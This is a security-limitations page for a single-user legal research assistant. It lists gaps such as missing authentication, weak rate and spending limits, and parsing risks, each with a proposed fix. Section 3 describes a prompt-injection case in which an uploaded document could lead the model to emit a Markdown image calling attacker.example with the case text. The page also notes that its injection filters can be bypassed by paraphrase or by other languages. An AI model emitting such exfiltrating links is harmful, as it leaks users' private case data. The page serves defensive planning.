# Security: known limitations

Jura Bot Compact is built as a **single-user** research assistant. It defends against misuse of the model
itself (prompt injection, prompt leaks, off-topic and harmful requests, bad input; see
[Architecture → Security](architecture.md#security)). It does **not** defend against misuse of the
deployment: anyone who can open the URL is treated as the one trusted user. This page lists the gaps that
follow from that, so they are known before the app is shared, and how each could be closed.

None of these is fixed yet. They are ordered by severity for a public deployment such as the one on Render.

## Do this first (no code change)

Set a **credit limit on the OpenRouter key** the app uses (OpenRouter dashboard → *Keys* → the key → *Credit
limit*, e.g. $5). Whatever else goes wrong, it caps the money an attacker or a bug can spend. Use a separate key
for the deployment, so it can be revoked without affecting local work.

## Limitations

### 1. No authentication (high)

Anyone with the URL can use every part of the app. There are no accounts, no password and no roles.

- **Spending:** every case, follow-up question and evaluation is paid with the deployment's OpenRouter key.
- **Other people's cases:** saved sessions (`sessions/`, one JSON file each) are listed in the sidebar for
  **every** visitor, with the original case text, the answers and the ratings. Pseudonymization is not offered
  in this version, so names and other personal data in case texts are visible to anyone who opens the app, and
  any visitor can delete any session.
- **Settings for everyone:** any visitor can open *Settings*, run the evaluations (cents each, as often as
  they like), add cases and laws, and remove documents that others added. The knowledge base is shared, so these
  changes affect all visitors.

**Possible fix:** a login for the whole app before anything else renders. Either a shared password kept in the
host's environment (compared with `hmac.compare_digest`), with a second admin password for *Settings*; or
Streamlit's built-in OIDC login (`st.login`, e.g. with Google), which also allows per-person sessions later.
Keep sessions per user (a folder per account) instead of one shared list.

### 2. No spending cap, and one shared rate limit (high)

`safety.RateLimiter` allows 30 new cases and follow-up questions per hour (`config.RATE_LIMIT`), counted for the
**whole app**.

- It does not cover the other actions that call the API: the evaluations (up to 27–54 answers and as many
  judge calls per run), switching the search mode (matches the case again), *Add cases*, *Add a law* and
  switching laws on (embedding).
- Because the count is shared, one visitor can use up the hour's quota and lock everyone else out.
- There is no daily or monthly budget: the app records the cost of every call (`core/usage.py`) but never
  stops when a sum is reached.

The production evaluation's judge calls are capped by their own daily budget (*Settings → Developer*, US$ 1 by
default; `monitor.spent_today`), but that budget covers only the judges, not the answers.

**Possible fix:** one limiter around every action that calls the model or the embeddings, counted per user
once there is a login; a daily budget that disables those actions when the recorded cost reaches it; the
evaluations only for the admin.

### 3. Data can leak through links and images in answers (medium)

Answers are rendered as Markdown (`ui/views.render_message`). If an uploaded document contains a hidden
instruction that the model follows despite the rules, the answer could contain an image such as
`![](https://attacker.example/?q=<the case text>)`. The browser loads the image as soon as the answer is shown,
and the case text goes to that server without a click. Links work the same way, but need a click.

The existing defences make this less likely (passages are marked as data, suspicious passages are flagged,
questions with injection patterns are blocked), but they are rules for the model and can be bypassed.

**Possible fix:** remove Markdown images from answers and show links to unknown domains as plain text
(allow-list: gesetze-im-internet.de, recht.nrw.de, the Federal Anti-Discrimination Agency), before the answer is
shown or saved.

### 4. Unbounded unpacking and parsing (low)

- *Add a law* checks the size of the downloaded zip (≤ 20 MB) and the size of the parsed text, but not the size
  of the XML file **inside** the zip before unpacking it. A zip bomb could exhaust the server's memory. The
  download only comes from gesetze-im-internet.de, so this needs that site to be compromised.
- Uploaded PDFs are limited to 5 MB, but not in pages. A crafted PDF can make `pypdf` slow or memory-hungry.

**Possible fix:** check `ZipInfo.file_size` before `archive.read` (e.g. ≤ 50 MB); read at most a fixed number of
PDF pages (e.g. 200).

### 5. Error messages show internal details (low)

When an answer fails, the chat shows `Sorry, something went wrong: <exception text>`. Exception texts can
contain URLs, model names, file paths or parts of an API response.

**Possible fix:** show a general message with a short error id, and write the details (without case text) to
the log under that id.

### 6. No dependency audit (low)

Dependencies are pinned in `uv.lock`, but nothing checks them for published vulnerabilities.

**Possible fix:** a `pip-audit` (or `uv`-based) job in CI, or Dependabot security updates on the repository.

## Limits of the existing defences

- The injection patterns and the prompt rules reduce the risk but can be bypassed, for example by paraphrasing
  or by other languages. A public deployment should add a moderation model.
- The canary only detects a leaked system prompt if the model copies the marker. A paraphrased prompt is not
  detected.
- Sessions are stored unencrypted on the server's disk. On Render's free plan they are lost on restart, which
  limits how long they are exposed, but also means they are not a reliable record.
- Render's HTTPS and Streamlit's XSRF protection are relied on as they are; the app sets no extra security
  headers.
